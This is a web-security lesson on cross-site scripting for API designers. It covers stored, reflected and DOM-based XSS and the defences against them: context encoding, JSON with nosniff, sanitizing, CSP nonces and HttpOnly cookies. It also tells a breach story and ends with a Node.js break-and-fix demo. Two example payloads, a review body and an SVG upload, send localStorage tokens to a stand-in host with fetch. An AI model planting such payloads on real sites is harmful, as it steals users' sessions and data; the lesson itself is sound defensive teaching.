# XSS

*API Design › API Security*

Source: https://algorithmxlr8.io/api-design/xss

A buyer opens a painter's shop page and reads a review. Hidden inside it is a script someone typed last week. Your API stored and returned it and the page placed it in the HTML. This is **Cross Site Scripting** or XSS. The script now runs on your site as the buyer. It can read the page and call your APIs and send any token in localStorage away.

![An attacker saves a review with a script. The API stores it and returns it in JSON. The page puts it in innerHTML so the script runs as the buyer](../images/xss/overview.png)

*The API never runs the script yet it carries it to every visitor.*

This lesson covers the three kinds of XSS and why an API is part of the problem. Then it builds the defences from encoding by context to CSP and HttpOnly cookies. A story from Madhubani shows one painter bio leaking 14,600 buyer records. Then you will break and fix a review page in Node.js.

---

## 1. Understanding the Words

These terms come up in every XSS discussion.

- **XSS:** Someone else's script runs in your user's browser on your site.
- **Payload:** The attack text such as `<img src=x onerror=steal()>`.
- **Sink:** A place where text becomes live HTML or code such as innerHTML.
- **Output encoding:** Turning special characters into safe forms so the browser shows them as text.
- **Sanitizing:** Keeping only allowed tags and attributes in rich text.
- **Content Security Policy:** A header that tells the browser which scripts may run.
- **Nonce:** A random value made fresh for each page load. Only script tags carrying it may run.
- **HttpOnly:** A cookie flag that hides the cookie from page scripts.

> 💡 **Think of It Like This**
> 
> Think about a local FM jockey who reads listener SMS messages live on air.
> 
> One night a message asks her to read out the studio door code. A careless jockey obeys. A careful one says a listener wrote this and reads it as a quote.
> 
> The station ignores any order without its stamp. Its door code sits in a drawer she cannot open.
> 
> **The message is the user text your API stores and the jockey is the browser. Obeying it is a script running. Reading it as a quote is output encoding. The stamp is a CSP nonce and the drawer is an HttpOnly cookie.**

---

## 2. What an Injected Script Can Do

The script runs with your origin. To the browser it is your own code.

- **Read the page** with names and addresses and the CSRF token in a meta tag.
- **Call your APIs as the user.** Same origin requests carry the cookies so CORS and CSRF checks pass.
- **Steal tokens** from localStorage or sessionStorage or a readable cookie in one line.
- **Change the page** to draw a fake login box or swap a UPI ID.

- **CSRF**: Another site makes the browser send a request. It works blind and never reads the reply. Tokens and SameSite stop it.
- **XSS**: The script runs inside your own page. It reads replies and the CSRF token too. No CSRF defence helps once it runs.

---

## 3. The Three Kinds of XSS

All three end with a script in your page. They differ in where the payload lives.

![Stored XSS sits in your database and reaches every visitor. Reflected XSS sits in a link the server echoes back. DOM based XSS sits in the URL fragment and page script writes it in](../images/xss/kinds.png)

*Stored hits every viewer while the other two need a click.*

**Stored.** A buyer posts a review and the API saves it. Every visitor to the shop page gets the payload.

```plaintext
POST /reviews
Content-Type: application/json

{"text": "<img src=x onerror=fetch('//statspixel.example/t?'+localStorage.token)>"}
```

**Reflected.** The server copies part of the request into an HTML reply and the attacker sends the victim a link.

```plaintext
GET /search?q=<script>steal()</script>

HTTP/1.1 200 OK
Content-Type: text/html

<p>No paintings for <script>steal()</script></p>
```

**DOM based.** Page script writes part of the URL into the page. The fragment after # never reaches the server so its logs show nothing.

```js
const tab = decodeURIComponent(location.hash.slice(1));
document.querySelector("#title").innerHTML = "Showing " + tab;
```

---

## 4. Why APIs Matter Here

The browser runs the script but the API carries it.

| API Choice | Risky | Safe |
|---|---|---|
| What it stores | Text already HTML encoded or cleaned with a regex | The typed text within length limits |
| What it returns | User text in a text/html reply or HTML error page | JSON with the right Content-Type and nosniff |
| Who it expects | One web page as the only reader | Pages and apps and emails and admin screens |

One review appears on the shop page and the moderation screen and an order email. The API cannot know which encoding each needs. So it keeps data as data and every renderer encodes.

![The API stores text raw and returns JSON with nosniff. The frontend encodes it. CSP and HttpOnly add two more layers](../images/xss/layers.png)

*Two layers belong to the API and three belong to the page.*

---

## 5. Encode Output for Its Context

Encoding is the main defence. The frontend applies it at render time and the right kind depends on where the text lands.

| Context | Example | How to Make It Safe |
|---|---|---|
| HTML body | `<p>{text}</p>` | Turn `& < >` into entities |
| Attribute | `value="{text}"` | Always quote it and encode both quote marks |
| URL | `href="{link}"` | Allow only http and https. Use encodeURIComponent for query values |
| JavaScript | `const shop = {text}` | Prefer a data attribute. Otherwise JSON.stringify and escape `<` |

React and Vue and Angular encode template text for you. Not every framework checks the scheme of a link so check it yourself.

> **Golden Rule**
> 
> Encode at the point of output for the exact context. HTML encoding inside a URL or a script block does not protect you.

---

## 6. Serve JSON and Never HTML

An API reply is only dangerous when the browser treats it as a page. Your headers decide that.

```plaintext
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
X-Content-Type-Options: nosniff
Content-Security-Policy: default-src 'none'; frame-ancestors 'none'

{"query":"<script>steal()</script>","results":[]}
```

- **application/json** makes a browser show the text and run nothing.
- **nosniff** from the Content Types lesson stops a browser guessing that a reply is HTML.
- **A strict CSP on API replies** means even a mistaken render loads nothing.
- **Errors are JSON too.** An HTML error page that echoes `Unknown field <script>` is reflected XSS.

Never return user text as text/html. A route that truly renders HTML must encode every value on the server.

---

## 7. Sanitize Rich Text With an Allow List

Painters want bold words and links in a bio. Encoding would show the tags as text so you sanitize instead.

- Use a tested library such as DOMPurify in the browser or sanitize-html in Node.js.
- Allow a short list of tags and attributes and drop all others.
- Never strip tags with your own regex because browsers parse broken HTML in surprising ways.
- Sanitize at render time and keep the stored text as typed.

```js
import DOMPurify from "dompurify";

bioBox.innerHTML = DOMPurify.sanitize(painter.bio, {
  ALLOWED_TAGS: ["b", "i", "p", "br", "a"],
  ALLOWED_ATTR: ["href"],
});
```

DOMPurify also drops `javascript:` links and inline handlers. Change nothing in the HTML after it runs.

---

## 8. Content Security Policy and HttpOnly Cookies

One missed spot can still slip through. CSP and HttpOnly limit the harm it causes.

```plaintext
Content-Security-Policy: default-src 'self'; script-src 'nonce-r4Nd0mV4lu3'; object-src 'none'; base-uri 'none'; report-uri /csp-reports; report-to csp
Reporting-Endpoints: csp="https://artisanwall.in/csp-reports"
```

| Directive | What It Does |
|---|---|
| `script-src 'nonce-...'` | Only script tags with this page load's nonce run |
| No `'unsafe-inline'` | Inline handlers and injected script tags are blocked |
| `object-src 'none'` | Blocks old plugin content |
| `base-uri 'none'` | Stops an injected base tag moving your script paths |
| `report-uri` and `report-to` | Each block is reported. Older browsers only read report-uri |

![A script whose nonce matches the header runs. Any other script or inline handler is blocked and reported to the CSP endpoint](../images/xss/csp.png)

*A missed encoding becomes a blocked script and a report.*

Start with `Content-Security-Policy-Report-Only` to collect reports without blocking. Fix the old inline scripts it finds and then enforce.

**HttpOnly** hides the session cookie from scripts. It stops theft but not abuse because a script can still call your API while the tab is open. Tokens in localStorage are worse since a copy works for days.

> **Golden Rule**
> 
> CSP and HttpOnly are a second layer. Correct encoding is still the first.

---

## 9. Dangerous Sinks in Frameworks

Frameworks stay safe until you use their escape hatches.

| Sink | Where | Safer Choice |
|---|---|---|
| `innerHTML` and `insertAdjacentHTML` | Plain DOM | `textContent` or building elements |
| `dangerouslySetInnerHTML` | React | Normal JSX text or sanitized HTML |
| `v-html` | Vue | Mustache text or sanitized HTML |
| `bypassSecurityTrustHtml` | Angular | Let Angular sanitize the binding |
| `href` from user input | Any | A scheme check for http and https |

Keep raw HTML in one component that always sanitizes and lint for these sinks in every other file.

---

## 10. Uploads That Run as Your Site

An SVG image can hold a script and an uploaded HTML file is a whole page.

```html
<svg xmlns="http://www.w3.org/2000/svg">
  <script>fetch("//statspixel.example/t?" + localStorage.token)</script>
</svg>
```

Opened from `artisanwall.in/uploads` as `image/svg+xml` this file runs as your site. Inside an img tag it cannot run scripts.

- Serve uploads from a separate domain with no cookies or tokens.
- Send `Content-Disposition: attachment` for anything but plain images.
- Add nosniff and `Content-Security-Policy: sandbox` to file replies.
- Refuse SVG and HTML uploads or re-encode pictures as PNG or JPEG.

---

## 11. Store Raw and Encode on Output

Some teams encode text before saving it. It feels safe and causes new bugs.

![Encoding before storage shows entities in the page and app and leaves links unsafe. Storing raw keeps the typed text and encodes at output](../images/xss/storage.png)

*Encode once at the place where the text is shown.*

- **Wrong context.** HTML encoding does nothing for a `javascript:` link.
- **Double encoding.** The web page encodes again and buyers see `&amp;` on screen.
- **Other readers.** Apps and CSV exports and search show the entities as they are.
- **Old rows.** Fixing an encoder later means rewriting stored data.

Check type and length on input and keep the text as typed. A later lesson in this module covers checks on the way in.

---

## 12. A Real Story: The Painter Bio That Leaked 14,600 Buyers

Madhubani in north Bihar gives its name to a painting style of natural colours and fine lines. Women in villages like Jitwarpur paint fish and peacocks on paper and cloth.

A startup there runs a marketplace where about 1,900 painters sell to buyers across India and abroad. Founder Sushmita Pathak runs it and developer Saurav Mallik built the React frontend and Node.js API.

Painters wanted bold words and video links in their bios. So Saurav stored the bio as HTML and showed it with dangerouslySetInnerHTML. The login JWT lasted 30 days and lived in localStorage.

Before Diwali a new painter account saved a bio with a hidden image tag whose onerror sent the token to statspixel.example. The profile link went round buyer groups as a Diwali sale and 1,140 buyers opened it in 19 hours. Two moderators checking new profiles opened it as well.

A moderator token could call the admin export API and the attacker downloaded 14,600 buyer records. Two weeks later buyers got calls quoting their real orders and asking for a ₹499 courier fee. After 60 complaints Saurav found the export call from an unknown IP.

![A fake painter's bio holds a script that dangerouslySetInnerHTML runs. It sends buyer and moderator tokens away and 14,600 records are exported](../images/xss/story.png)

*The API stored and returned the bio and the page ran it.*

Sushmita warned every buyer that night.

> 💡 **Step by Step**
> 
> - Saurav revoked every token and made all users log in again.
> - The bio stays stored as typed and renders through DOMPurify with five allowed tags.
> - He removed three other uses of dangerouslySetInnerHTML and added a lint rule.
> - Sessions moved from localStorage to an HttpOnly Secure SameSite cookie.
> - A CSP with nonces ran in report only mode for a week and then started blocking.
> - The admin export now needs a fresh OTP and returns at most 500 rows.

Three months later the same trick came back. CSP blocked it and the report reached Saurav within minutes.

---

## 13. Break and Fix a Review Page in Node.js

This demo puts one payload into four contexts with and without encoding. Then it runs a review API and judges each reply as a browser would.

The code needs Node.js 18 or newer and uses no packages.

```js
import http from "node:http";
import { randomBytes } from "node:crypto";

const SITE = "https://artisanwall.in";
const reviews = [];
const SVG = `<svg xmlns="http://www.w3.org/2000/svg"><script>steal()</script></svg>`;

const escapeHtml = (s) => String(s).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]);
const shown = (h) => h.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, "&");
const jsString = (s) => JSON.stringify(String(s)).replace(/</g, "\\u003c").replace(/>/g, "\\u003e").replace(/&/g, "\\u0026");
const safeUrl = (s) => {
  try {
    const u = new URL(s, SITE);
    return ["http:", "https:"].includes(u.protocol) ? u.href : "#";
  } catch {
    return "#";
  }
};
const runs = (h) => (h.match(/<script/g) ?? []).length > 1 || /<img|\son\w+="|href="javascript:/i.test(h);

const contexts = [
  ["html body", "<img src=x onerror=steal()>", (v) => `<p>${v}</p>`, (v) => `<p>${escapeHtml(v)}</p>`],
  ["attribute", `x" autofocus onfocus="steal()`, (v) => `<input value="${v}">`, (v) => `<input value="${escapeHtml(v)}">`],
  ["url", "javascript:steal()", (v) => `<a href="${v}">shop</a>`, (v) => `<a href="${escapeHtml(safeUrl(v))}">shop</a>`],
  ["script", "</script><script>steal()</script>", (v) => `<script>const shop = "${v}";</script>`, (v) => `<script>const shop = ${jsString(v)};</script>`],
];

console.log("== one payload in each context");
for (const [name, payload, naive, safe] of contexts) {
  const a = naive(payload);
  const b = safe(payload);
  console.log(name);
  console.log(`  naive    ${runs(a) ? "RUNS" : "safe"}  ${a}`);
  console.log(`  encoded  ${runs(b) ? "RUNS" : "safe"}  ${b}`);
}
const wrong = `<a href="${escapeHtml("javascript:steal()")}">shop</a>`;
console.log(`html encoding inside a url  ${runs(wrong) ? "RUNS" : "safe"}  ${wrong}`);

const API_HEADERS = {
  "content-type": "application/json; charset=utf-8",
  "x-content-type-options": "nosniff",
  "content-security-policy": "default-src 'none'; frame-ancestors 'none'",
};

const server = http.createServer(async (req, res) => {
  let raw = "";
  for await (const chunk of req) raw += chunk;
  const url = new URL(req.url, SITE);
  const json = (status, data) => res.writeHead(status, API_HEADERS).end(JSON.stringify(data));
  if (req.method === "POST" && url.pathname === "/reviews") {
    const { text } = JSON.parse(raw);
    if (typeof text !== "string" || text.length > 500) return json(422, { error: "bad_text" });
    reviews.push({ id: reviews.length + 1, text });
    return json(201, reviews.at(-1));
  }
  if (url.pathname === "/reviews") return json(200, reviews);
  if (url.pathname === "/old/search") return res.writeHead(200, { "content-type": "text/html" }).end(`<p>No paintings for ${url.searchParams.get("q")}</p>`);
  if (url.pathname === "/search") return json(200, { query: url.searchParams.get("q"), results: [] });
  if (url.pathname === "/old/files/f7.svg") return res.writeHead(200, { "content-type": "image/svg+xml" }).end(SVG);
  if (url.pathname === "/files/f7.svg") {
    return res.writeHead(200, {
      "content-type": "application/octet-stream",
      "content-disposition": `attachment; filename="f7.svg"`,
      "x-content-type-options": "nosniff",
      "content-security-policy": "sandbox; default-src 'none'",
    }).end(SVG);
  }
  if (url.pathname === "/") {
    const nonce = randomBytes(16).toString("base64");
    const list = reviews.map((r) => `<li>${url.searchParams.has("bug") ? r.text : escapeHtml(r.text)}</li>`).join("");
    res.writeHead(200, {
      "content-type": "text/html; charset=utf-8",
      "x-content-type-options": "nosniff",
      "content-security-policy": `default-src 'self'; script-src 'nonce-${nonce}'; object-src 'none'; base-uri 'none'; report-uri /csp-reports; report-to csp`,
      "reporting-endpoints": `csp="${SITE}/csp-reports"`,
    });
    return res.end(`<!doctype html><ul>${list}</ul><script nonce="${nonce}" src="/app.js"></script>`);
  }
  json(404, { error: "not_found" });
});

await new Promise((r) => server.listen(0, r));
const base = `http://127.0.0.1:${server.address().port}`;
const call = async (path, body) => {
  const res = await fetch(base + path, body ? { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) } : {});
  return { status: res.status, h: res.headers, text: await res.text() };
};
const browser = ({ h, text }) => {
  if ((h.get("content-disposition") ?? "").startsWith("attachment")) return "the browser downloads it and never renders it";
  if (/^(application\/json)/.test(h.get("content-type")) && h.get("x-content-type-options") === "nosniff") return "the browser treats it as data and never renders it";
  if (/^(text\/html|image\/svg\+xml)/.test(h.get("content-type")) && /<script|<img/.test(text)) return "the browser renders it as artisanwall.in and the payload RUNS";
  return "plain text";
};
const line = (label, r) => {
  const tags = [r.h.get("content-type"), r.h.get("x-content-type-options"), r.h.get("content-disposition")?.split(";")[0], r.h.get("content-security-policy")?.startsWith("sandbox") ? "sandbox" : undefined];
  console.log(`${label.padEnd(26)}${r.status} ${tags.filter(Boolean).join(" | ")}`);
};

console.log("\n== the API");
for (const text of ["Fish & peacock motif <3", "<img src=x onerror=steal()>", "<script>steal()</script>"]) {
  const r = await call("/reviews", { text });
  console.log(`${"POST /reviews".padEnd(26)}${r.status} stored as typed: ${JSON.parse(r.text).text}`);
}
const q = encodeURIComponent("<script>steal()</script>");
for (const [label, path] of [["GET /reviews", "/reviews"], ["GET /old/search?q=...", `/old/search?q=${q}`], ["GET /search?q=...", `/search?q=${q}`], ["GET /old/files/f7.svg", "/old/files/f7.svg"], ["GET /files/f7.svg", "/files/f7.svg"]]) {
  const r = await call(path);
  line(label, r);
  if (!path.includes("files")) console.log(`  ${r.text}`);
  console.log(`  ${browser(r)}`);
}

console.log("\n== CSP on the page shell");
const one = await call("/");
const two = await call("/?bug=1");
const csp = two.h.get("content-security-policy");
const nonce = csp.match(/'nonce-([^']+)'/)[1];
console.log(`policy  ${csp.replace(nonce, "<random>")}`);
console.log(`nonce changes on every load  ${one.h.get("content-security-policy") !== csp}`);
console.log(`safe page has injected tags  ${/<li><(img|script)/.test(one.text)}`);
console.log("page with an encoding bug:");
for (const tag of two.text.match(/<script[^>]*>|<img[^>]*>/g)) {
  const verdict = tag.includes(`nonce="${nonce}"`) ? "runs" : /\son\w+=/.test(tag) ? "blocked: inline handler" : "blocked: no nonce";
  console.log(`  ${tag.replace(nonce, "<random>").padEnd(44)}${verdict}`);
}
console.log(`  each blocked tag is reported to ${two.h.get("reporting-endpoints").split("=")[1].replace(/"/g, "")}`);

console.log("\n== encode before storage or store raw");
const typed = "Fish & peacock motif <3";
const early = escapeHtml(typed);
console.log(`${"typed by the buyer".padEnd(26)}${typed}`);
console.log(`${"encoded then stored".padEnd(26)}${early}`);
console.log(`${"  web page shows".padEnd(26)}${shown(escapeHtml(early))}`);
console.log(`${"  mobile app shows".padEnd(26)}${early}`);
console.log(`${"  length check sees".padEnd(26)}${early.length} characters`);
console.log(`${"stored raw".padEnd(26)}${typed}`);
console.log(`${"  web page shows".padEnd(26)}${shown(escapeHtml(typed))}`);
console.log(`${"  mobile app shows".padEnd(26)}${typed}`);
console.log(`${"  length check sees".padEnd(26)}${typed.length} characters`);

server.close();
```

Save the file as xss.mjs and run `node xss.mjs` in a terminal.

```plaintext
== one payload in each context
html body
  naive    RUNS  <p><img src=x onerror=steal()></p>
  encoded  safe  <p>&lt;img src=x onerror=steal()&gt;</p>
attribute
  naive    RUNS  <input value="x" autofocus onfocus="steal()">
  encoded  safe  <input value="x&quot; autofocus onfocus=&quot;steal()">
url
  naive    RUNS  <a href="javascript:steal()">shop</a>
  encoded  safe  <a href="#">shop</a>
script
  naive    RUNS  <script>const shop = "</script><script>steal()</script>";</script>
  encoded  safe  <script>const shop = "\u003c/script\u003e\u003cscript\u003esteal()\u003c/script\u003e";</script>
html encoding inside a url  RUNS  <a href="javascript:steal()">shop</a>

== the API
POST /reviews             201 stored as typed: Fish & peacock motif <3
POST /reviews             201 stored as typed: <img src=x onerror=steal()>
POST /reviews             201 stored as typed: <script>steal()</script>
GET /reviews              200 application/json; charset=utf-8 | nosniff
  [{"id":1,"text":"Fish & peacock motif <3"},{"id":2,"text":"<img src=x onerror=steal()>"},{"id":3,"text":"<script>steal()</script>"}]
  the browser treats it as data and never renders it
GET /old/search?q=...     200 text/html
  <p>No paintings for <script>steal()</script></p>
  the browser renders it as artisanwall.in and the payload RUNS
GET /search?q=...         200 application/json; charset=utf-8 | nosniff
  {"query":"<script>steal()</script>","results":[]}
  the browser treats it as data and never renders it
GET /old/files/f7.svg     200 image/svg+xml
  the browser renders it as artisanwall.in and the payload RUNS
GET /files/f7.svg         200 application/octet-stream | nosniff | attachment | sandbox
  the browser downloads it and never renders it

== CSP on the page shell
policy  default-src 'self'; script-src 'nonce-<random>'; object-src 'none'; base-uri 'none'; report-uri /csp-reports; report-to csp
nonce changes on every load  true
safe page has injected tags  false
page with an encoding bug:
  <img src=x onerror=steal()>                 blocked: inline handler
  <script>                                    blocked: no nonce
  <script nonce="<random>" src="/app.js">     runs
  each blocked tag is reported to https://artisanwall.in/csp-reports

== encode before storage or store raw
typed by the buyer        Fish & peacock motif <3
encoded then stored       Fish &amp; peacock motif &lt;3
  web page shows          Fish &amp; peacock motif &lt;3
  mobile app shows        Fish &amp; peacock motif &lt;3
  length check sees       30 characters
stored raw                Fish & peacock motif <3
  web page shows          Fish & peacock motif <3
  mobile app shows        Fish & peacock motif <3
  length check sees       23 characters
```

Here is what each part of the code does.

1. **escapeHtml and jsString and safeUrl.** One encoder for each context.
2. **runs.** A rough test for injected tags and handlers and `javascript:` links.
3. **The server.** POST stores reviews as typed and JSON routes share API_HEADERS. The old routes keep the reflected bug and the SVG on the main domain.
4. **The page shell.** Puts a fresh nonce in the CSP header and in its own script tag. The bug query skips encoding to test CSP alone.
5. **browser.** Reads the headers to decide whether a reply renders or stays data or downloads.
6. **The last part.** Compares encoding before storage with storing raw.

Every naive line runs and every encoded line is safe. HTML encoding inside a URL still runs because `javascript:steal()` has nothing to encode. The JSON replies hold the same payload as the old search page yet stay harmless. CSP blocks both injected tags on the buggy page.

Try these changes yourself.

1. Change the URL payload to ` JaVaScRiPt:steal()` with a leading space and confirm that safeUrl still returns #.
2. Serve /search as text/html without nosniff and watch its verdict change.
3. Render a review with a link through the sanitize-html package allowing only `a` and `b` tags.

---

## 14. Common Mistakes

Most XSS holes start with one shortcut.

- Putting API data into innerHTML or dangerouslySetInnerHTML or v-html.
- Using HTML encoding for URLs and script blocks.
- Returning user text or error messages as text/html.
- Stripping tags with a home made regex.
- Keeping long lived tokens in localStorage.
- Serving uploaded SVG files from the main domain.

---

## 15. Interview Questions

XSS questions test whether you know where each defence lives.

| Question | Short Answer |
|---|---|
| What is XSS? | Injected script runs in a user's browser on your site with that user's access. |
| What are the three kinds? | Stored in your database and reflected from the request and DOM based in page script. |
| Why should an API designer care? | The API stores and returns the payload. Its headers decide whether a reply can render as HTML. |
| What is the main defence? | Encoding at render time for the exact context. Body and attribute and URL and JavaScript differ. |
| Should you encode before saving? | No. Store raw text because the output context is only known later. |
| How does CSP help? | Only scripts with the page nonce run. Inline handlers and injected tags are blocked and reported. |
| Does HttpOnly stop XSS? | No. The script cannot read the cookie but can still call the API while the page is open. |

---

## 16. Quick Revision

Here is the whole lesson in a few lines.

- XSS runs foreign script on your site with the user's access.
- Stored and reflected and DOM based differ in where the payload lives.
- APIs keep raw text and return JSON with nosniff and never text/html.
- The frontend encodes for the exact context and sanitizes rich text.
- CSP nonces and HttpOnly cookies limit the harm of a missed spot.
- Avoid raw HTML sinks and serve uploads from another domain.

The next lesson **SQL Injection** looks at the same mistake on the server where user text turns into database code.
